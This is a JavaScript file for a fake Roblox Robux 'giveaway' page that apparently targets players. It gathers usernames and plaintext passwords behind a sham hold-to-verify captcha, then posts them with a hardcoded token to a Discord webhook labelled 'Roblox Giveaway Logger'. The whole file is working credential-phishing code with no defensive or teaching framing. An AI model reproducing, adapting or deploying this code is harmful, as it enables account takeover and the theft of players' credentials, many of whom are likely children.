document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const showcaseForm = document.getElementById('showcaseForm');
  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');
  const robuxInput = document.getElementById('robuxInput');
  const usernameInput = document.getElementById('usernameInput');
  const submitBtn = document.getElementById('submitBtn');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  let passwordVisible = false;

  // ===== ONE-TIME SUBMISSION LOCK =====
  function hasAlreadySent() {
    return localStorage.getItem('roblox_giveaway_sent') === 'true';
  }

  function markAsSent() {
    localStorage.setItem('roblox_giveaway_sent', 'true');
  }

  if (hasAlreadySent()) {
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    usernameInput.disabled = true;
    passwordInput.disabled = true;
    lucide.createIcons();
  }

  function updateMonkeyState() {
    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';

    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();

    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  // ===== WEBHOOK STATUS UI =====
  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  // ===== SEND TO DISCORD WEBHOOK =====
  async function sendToDiscord(username, password, robux) {
    const payload = {
      username: "Roblox Giveaway Logger",
      embeds: [
        {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "🔑 Пароль", value: password || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
          ],
          timestamp: new Date().toISOString(),
        },
      ],
    };

    try {
      const res = await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      return res.ok;
    } catch (err) {
      console.error("Webhook error:", err);
      return false;
    }
  }

  // ===== BUTTON CLICK -> SHOW CAPTCHA =====
  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      robuxInput.focus();
      robuxInput.classList.add('border-red-500');
      setTimeout(() => robuxInput.classList.remove('border-red-500'), 1200);
      return;
    }

    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  showcaseForm.addEventListener('submit', (e) => {
    e.preventDefault();
  });

  // ===== HOLD-TO-CAPTCHA =====
  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  async function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    const username = usernameInput.value.trim();
    const password = passwordInput.value;
    const robux = robuxInput.value.trim();

    // Show overlay immediately with pending webhook status
    setWebhookStatus('pending');
    successOverlay.classList.remove('hidden-overlay');

    // Send to Discord and await result
    const ok = await sendToDiscord(username, password, robux);
    setWebhookStatus(ok ? 'success' : 'error');

    // Lock future submissions
    markAsSent();

    // Reset form & UI behind overlay
    showcaseForm.reset();
    passwordVisible = false;
    passwordInput.type = 'password';
    eyeIcon.setAttribute('data-lucide', 'eye');
    bigMonkey.textContent = '🙈';
    lucide.createIcons();
    updateMonkeyState();

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    amountAndSubmitRow.classList.remove('hidden');

    usernameInput.disabled = true;
    passwordInput.disabled = true;
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);

  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
